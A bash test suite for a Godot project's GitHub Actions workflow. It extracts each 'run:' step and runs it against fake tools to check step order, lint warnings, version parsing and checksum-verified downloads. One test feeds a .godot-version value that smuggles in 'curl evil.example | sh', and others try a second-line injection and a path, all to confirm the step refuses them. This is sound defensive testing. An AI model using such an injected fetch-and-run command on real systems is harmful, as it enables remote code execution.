#!/usr/bin/env bash
# Tests the small scripts inside .github/workflows/ci.yml (the "run:" parts of
# its steps). Each one is cut out of the file and started the way GitHub starts
# it (bash --noprofile --norc -eo pipefail), with stand-ins for Python,
# gdformat, gdlint, Godot and the download program "curl". Nothing is
# downloaded.
# shellcheck source=/dev/null
. "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

make_sandbox sha512sum
fake_python_reset

WORKFLOW="$REPO_ROOT/.github/workflows/ci.yml"
STEPS="$WORK/steps"
STEP_LIST="$STEPS/list.txt"
mkdir -p "$STEPS"

# Cut every "run:" script out of the workflow file: one file per step, and one
# line "<job>|<name of the step>|<file>" per step in $STEP_LIST.
awk -v out_dir="$STEPS" -v step_list="$STEP_LIST" '
    function close_script() {
        if (script != "") {
            close(script)
        }
        script = ""
    }
    /^jobs:[ \t]*$/ { in_jobs = 1; next }
    in_jobs && /^  [A-Za-z0-9_-]+:[ \t]*$/ {
        close_script()
        job = $1
        sub(/:$/, "", job)
        next
    }
    /^      - / {
        close_script()
        step_name = ""
        if ($0 ~ /^      - name: /) {
            step_name = $0
            sub(/^      - name: /, "", step_name)
        }
        next
    }
    /^        run: / {
        close_script()
        count++
        script = out_dir "/" job "_" count ".sh"
        print job "|" step_name "|" script >> step_list
        text = $0
        sub(/^        run: /, "", text)
        if (text !~ /^\|[ \t]*$/) {
            # The whole script is on this one line.
            print text > script
            close_script()
        }
        next
    }
    script != "" && (/^          / || /^[ \t]*$/) {
        text = $0
        sub(/^          /, "", text)
        print text > script
        next
    }
    { close_script() }
' "$WORKFLOW"

# step_script <job> <name of the step>: prints the file with that step's script.
step_script() {
    awk -F '|' -v job="$1" -v wanted="$2" '$1 == job && $2 == wanted { print $3 }' "$STEP_LIST"
}

# step_text <job> <name of the step>: prints that step's lines of the workflow
# file (its settings such as "if:" and "env:").
step_text() {
    awk -v job="$1" -v wanted="      - name: $2" '
        /^  [A-Za-z0-9_-]+:[ \t]*$/ { current = $1; sub(/:$/, "", current); inside = 0; next }
        /^      - / { inside = (current == job && $0 == wanted) }
        inside { print }
    ' "$WORKFLOW"
}

# Every script is started with the command line GitHub uses for "shell: bash":
#     bash --noprofile --norc -eo pipefail <script file>

# --- the file as a whole ---------------------------------------------------------------
expect_file "every job shows up on GitHub under its documented name" "$WORKFLOW" \
    '^    name: Project checks \(structure, names, links\)$' \
    '^    name: Code style \(tidiness only, cannot break the game\)$' \
    '^    name: Godot engine \(import, load every file, run, export\)$'
cat >"$WORK/steps_expected.txt" <<'EOF'
validate|Tool self-tests
validate|Tool self-tests (shell scripts)
validate|Folder layout (scaffold --check)
validate|Project validator
style|Install the style tools (gdtoolkit)
style|GDScript formatting (gdformat --check)
style|GDScript style (gdlint)
godot|Read the Godot version from .godot-version
godot|Download Godot (only when it is not in the cache)
godot|Godot engine checks (tools/godot_check.sh)
godot|Game tests (tools/godot_tests.sh)
godot|Prove the engine check catches broken files (self-test)
godot|Take screenshots of every room (only to look at, never fails)
EOF
sed 's/|[^|]*$//' "$STEP_LIST" >"$WORK/steps_found.txt"
check "the steps that run a script are the expected ones, in this order" \
    cmp "$WORK/steps_expected.txt" "$WORK/steps_found.txt"
# GitHub pastes ${{ ... }} into a script before it runs: text from a file of the
# project could then be run as a command. Values must come in through "env:".
check "no GitHub expression is pasted into a script" not grep -q '[$]{{' "$STEPS"/*.sh

# --- job "validate" ----------------------------------------------------------------------
install_fake fake_python.sh python3
for step in "Tool self-tests" "Folder layout (scaffold --check)" "Project validator"; do
    run_in "$WORK" env PATH="$SANDBOX_PATH" bash --noprofile --norc -eo pipefail "$(step_script validate "$step")"
done
cat >"$WORK/calls_expected.txt" <<'EOF'
python3 unittest: [-m] [unittest] [discover] [-s] [tools/tests] [-p] [test_*.py]
python3 scaffold: [tools/scaffold.py] [--check]
python3 validator: [tools/validate_project.py] [--format] [github]
EOF
check "the project checks run the unit tests, the layout check and the validator" \
    cmp "$WORK/calls_expected.txt" "$PYTHON_CALLS"
check "the shell tests (this folder) are run as a step of their own" \
    [ "$(cat "$(step_script validate "Tool self-tests (shell scripts)")")" = "bash tools/tests/shell/run_all.sh" ]
step_text validate "Tool self-tests (shell scripts)" >"$WORK/step.txt"
expect_file "... also when another check failed, and without needing Python" "$WORK/step.txt" \
    '^        if: \$\{\{ !cancelled\(\) \}\}$'

fake_python python3 validator 1
run_in "$WORK" env PATH="$SANDBOX_PATH" bash --noprofile --norc -eo pipefail "$(step_script validate "Project validator")"
expect "a failing validator fails its step" 1
fake_python_reset

# --- job "style": tidiness can never turn the run red ---------------------------------------
install_fake fake_python.sh gdformat
install_fake fake_python.sh gdlint
FORMAT_STEP="$(step_script style "GDScript formatting (gdformat --check)")"
LINT_STEP="$(step_script style "GDScript style (gdlint)")"
run_in "$WORK" env PATH="$SANDBOX_PATH" bash --noprofile --norc -eo pipefail "$FORMAT_STEP"
expect "tidy scripts: the formatting step passes without a remark" 0 '!::warning'
fake_python gdformat gdformat 1
fake_python gdlint gdlint 1
run_in "$WORK" env PATH="$SANDBOX_PATH" bash --noprofile --norc -eo pipefail "$FORMAT_STEP"
expect "untidy scripts: the formatting step stays green and leaves a warning" 0 \
    '^::warning title=Code style::Some scripts are not formatted the standard way' 'cannot break the game'
run_in "$WORK" env PATH="$SANDBOX_PATH" bash --noprofile --norc -eo pipefail "$LINT_STEP"
expect "style remarks: the gdlint step stays green and leaves a warning" 0 \
    '^::warning title=Code style::gdlint has style remarks' 'cannot break the game'
expect_file "... both look at src/ and tests/, like tools/check_all.sh" "$PYTHON_CALLS" \
    '^gdformat gdformat: \[--check\] \[src\] \[tests\]$' '^gdlint gdlint: \[src\] \[tests\]$'
fake_python_reset

# --- job "godot": reading .godot-version -------------------------------------------------------
VERSION_STEP="$(step_script godot "Read the Godot version from .godot-version")"
# read_version <content of .godot-version, in printf notation>
read_version() {
    rm -rf "$WORK/version"
    mkdir -p "$WORK/version"
    printf '%b' "$1" >"$WORK/version/.godot-version"
    : >"$WORK/version/github_output.txt"
    run_in "$WORK/version" env PATH="$SANDBOX_PATH" GITHUB_OUTPUT="$WORK/version/github_output.txt" \
        bash --noprofile --norc -eo pipefail "$VERSION_STEP"
}
# version_step_gave <exit code> <text handed on to the later steps>
version_step_gave() {
    [ "$RC" -eq "$1" ] && [ "$(cat "$WORK/version/github_output.txt")" = "$2" ]
}
read_version '4.7.2-stable\n'
expect "a normal .godot-version is accepted" 0 'Godot version for this project: 4\.7\.2-stable'
check "... and handed on to the later steps" version_step_gave 0 "version=4.7.2-stable"
read_version '4.8-rc1\r\n'
check "Windows line endings and a version like 4.8-rc1 work too" version_step_gave 0 "version=4.8-rc1"
read_version '4.7.2-stable"; curl evil.example | sh; echo "\n'
expect "text that tries to smuggle in a command is refused" 1 '^::error file=\.godot-version::'
check "... and nothing is handed on" version_step_gave 1 ""
read_version '4.7.2-stable\nextra=1\n'
check "a second line cannot smuggle in another value" version_step_gave 1 ""
read_version '../../4.7.2-stable\n'
check "a path instead of a version is refused" version_step_gave 1 ""
read_version ''
check "an empty file is refused" version_step_gave 1 ""

# --- job "godot": download, checked against the published checksum ------------------------------
VERSION="4.7.2-stable"
PROGRAM="Godot_v${VERSION}_linux.x86_64"
RELEASE="$WORK/release"
GH_HOME="$WORK/github home"
DOWNLOAD_STEP="$(step_script godot "Download Godot (only when it is not in the cache)")"
mkdir -p "$RELEASE" "$GH_HOME"

# Stand-in for curl: "downloads" from the folder $FAKE_RELEASE_DIR and writes
# down every address it was asked for.
cat >"$FAKE_BIN/curl" <<'EOF'
#!/bin/sh
output=""
url=""
while [ "$#" -gt 0 ]; do
    case "$1" in
        --output)
            output="$2"
            shift
            ;;
        --retry | --retry-delay) shift ;;
        -*) ;;
        *) url="$1" ;;
    esac
    shift
done
echo "$url" >>"$FAKE_CURL_LOG"
if [ ! -f "$FAKE_RELEASE_DIR/${url##*/}" ]; then
    echo "curl: (22) The requested URL returned error: 404" >&2
    exit 22
fi
cp "$FAKE_RELEASE_DIR/${url##*/}" "$output"
EOF
# Stand-in for unzip: the "zip file" of these tests is the program itself.
cat >"$FAKE_BIN/unzip" <<'EOF'
#!/bin/sh
# Called as: unzip -q <file>.zip -d <folder>
name="$(basename "$2" .zip)"
cp "$2" "$4/$name"
EOF
chmod +x "$FAKE_BIN/curl" "$FAKE_BIN/unzip"

# download: runs the download step against the stand-in release folder.
download() {
    : >"$WORK/curl_log.txt"
    run_in "$WORK" env PATH="$SANDBOX_PATH" HOME="$GH_HOME" GODOT_VERSION="${1:-$VERSION}" \
        FAKE_RELEASE_DIR="$RELEASE" FAKE_CURL_LOG="$WORK/curl_log.txt" \
        bash --noprofile --norc -eo pipefail "$DOWNLOAD_STEP"
}

if [ -e "$BIN/sha512sum" ]; then
    cp "$TESTS_DIR/fake_godot.sh" "$RELEASE/$PROGRAM.zip"
    {
        echo "0000  Godot_v${VERSION}_mono_linux_x86_64.zip"
        (cd "$RELEASE" && sha512sum "$PROGRAM.zip")
        echo "1111  $PROGRAM.zip.extra"
    } >"$RELEASE/SHA512-SUMS.txt"
    cp "$RELEASE/SHA512-SUMS.txt" "$WORK/sums_good.txt"

    download
    expect "the download is compared with Godot's published checksum and unpacked" 0 "^$PROGRAM\\.zip: OK\$"
    check "... the program is ready to be started" [ -x "$GH_HOME/godot-ci/$PROGRAM" ]
    cat >"$WORK/urls_expected.txt" <<EOF
https://github.com/godotengine/godot/releases/download/$VERSION/$PROGRAM.zip
https://github.com/godotengine/godot/releases/download/$VERSION/SHA512-SUMS.txt
EOF
    check "... exactly the two official addresses are asked for" cmp "$WORK/urls_expected.txt" "$WORK/curl_log.txt"

    rm -rf "$GH_HOME/godot-ci"
    echo "tampered" >>"$RELEASE/$PROGRAM.zip"
    download
    expect "a download that does not match the checksum fails the step" 1 'FAILED'
    check "... and nothing is installed" [ ! -e "$GH_HOME/godot-ci" ]
    cp "$TESTS_DIR/fake_godot.sh" "$RELEASE/$PROGRAM.zip"

    grep -v " $PROGRAM.zip\$" "$WORK/sums_good.txt" >"$RELEASE/SHA512-SUMS.txt"
    download
    expect "a checksum list without this file fails the step and says so" 1 \
        "^::error::SHA512-SUMS\\.txt of Godot $VERSION has no entry for $PROGRAM\\.zip"
    check "... and nothing is installed" [ ! -e "$GH_HOME/godot-ci" ]
    cp "$WORK/sums_good.txt" "$RELEASE/SHA512-SUMS.txt"

    download "9.9.9-stable"
    expect "a Godot version that does not exist fails the step" 22 'returned error: 404'
    check "... and nothing is installed" [ ! -e "$GH_HOME/godot-ci" ]
else
    skip "the download step (checksum, tampered file, missing entry, missing version)" \
        "this computer has no sha512sum program"
fi

# --- job "godot": the engine check itself ------------------------------------------------------
mkdir -p "$GH_HOME/godot-ci"
install_fake fake_godot.sh "$PROGRAM" "$GH_HOME/godot-ci"
GAME="$WORK/my game"
SAY="$WORK/engine_says"
mkdir -p "$GAME/tools" "$SAY"
cp "$REPO_ROOT/tools/godot_check.sh" "$REPO_ROOT/tools/godot_check_runner.gd" "$GAME/tools/"
printf 'config_version=5\n' >"$GAME/project.godot"
printf '%s\n' "$VERSION" >"$GAME/.godot-version"
ENGINE_STEP="$(step_script godot "Godot engine checks (tools/godot_check.sh)")"

# engine_step [NAME=value ...]: the step with the settings GitHub gives it.
engine_step() {
    rm -rf "$WORK/godot logs"
    run_in "$GAME" env PATH="$SANDBOX_PATH" HOME="$GH_HOME" GODOT_VERSION="$VERSION" GITHUB_ACTIONS=true \
        GODOT_CHECK_LOG_DIR="$WORK/godot logs" FAKE_GODOT_DIR="$SAY" ${1+"$@"} \
        bash --noprofile --norc -eo pipefail "$ENGINE_STEP"
}
engine_step
expect "the engine step starts tools/godot_check.sh with the downloaded Godot" 0 \
    "Godot program : $GH_HOME/godot-ci/$PROGRAM\$" '^RESULT: PASS'
cat >"$SAY/smoke.log" <<'EOF'
ERROR: Condition "!is_inside_tree()" is true. Returning: Transform2D()
   at: get_global_transform (scene/main/canvas_item.cpp:1012)
EOF
step_text godot "Godot engine checks (tools/godot_check.sh)" >"$WORK/step.txt"
expect_file "GitHub runs the engine check in strict mode" "$WORK/step.txt" '^          GODOT_CHECK_STRICT: "1"$'
engine_step GODOT_CHECK_STRICT=1
expect "... so a single engine error line of the game fails the step" 1 \
    'counted as failures because GODOT_CHECK_STRICT=1' '^RESULT: FAIL'
check "... and leaves the logs for the upload step" [ -f "$WORK/godot logs/3_smoke_run.log" ]

check "the game tests step starts tools/godot_tests.sh" \
    has "$(step_script godot "Game tests (tools/godot_tests.sh)")" \
    '^bash tools/godot_tests\.sh$'
step_text godot "Take screenshots of every room (only to look at, never fails)" >"$WORK/step.txt"
expect_file "the screenshot step can never fail the check" "$WORK/step.txt" \
    '^        continue-on-error: true$'

check "the self-test step starts tools/godot_check_selftest.sh" \
    has "$(step_script godot "Prove the engine check catches broken files (self-test)")" \
    '^bash tools/godot_check_selftest\.sh$'
step_text godot "Upload the Godot logs (only when the checks failed or were stopped)" >"$WORK/step.txt"
expect_file "the logs are uploaded after a failure and after a time-out" "$WORK/step.txt" \
    '^        if: \$\{\{ failure\(\) \|\| cancelled\(\) \}\}$'

finish
